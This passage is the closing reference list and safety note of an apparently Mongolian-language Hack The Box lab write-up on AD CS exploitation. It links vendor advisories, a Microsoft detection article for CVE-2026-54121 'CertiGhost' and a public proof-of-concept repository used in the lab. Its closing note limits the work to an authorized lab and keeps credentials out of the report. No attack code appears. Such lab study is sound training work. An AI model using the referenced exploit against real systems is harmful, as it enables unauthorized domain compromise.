2. [JetBrains — CVE-2026-63077 follow-up](https://blog.jetbrains.com/teamcity/2026/08/cve-2026-63077-update/) — засварын нэмэлт тайлбар.
3. [Microsoft — Detecting CVE-2026-54121 (CertiGhost)](https://techcommunity.microsoft.com/blog/microsoftthreatprotectionblog/detecting-cve-2026-54121-certighost-with-microsoft-defender/4542861) — AD CS-ийн chase fallback, шаардлагатай нөхцөл ба хамгаалалт.
4. [Microsoft Support — July 14, 2026 KB5099536, OS Build 26100.33158](https://support.microsoft.com/en-us/servicing/os/windows-server/2026/07/july-14-2026-kb5099536-os-build-26100-33158) — Windows Server 2025 update build.
5. [CertiGhost PoC — aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121) — лабораторид ашигласан PoC repository.

> **Аюулгүй ажиллагааны санамж:** Энэ тайлан нь зөвшөөрөгдсөн HTB лабораторийн орчинд хийсэн сургалтын ажлыг тэмдэглэсэн. Ижил аргыг эзэмшлийн эрхгүй системд хэрэглэх ёсгүй. `PASS`, NTLM hash, `.pfx`, `.ccache` зэрэг credential материалыг public тайланд оруулахгүй.
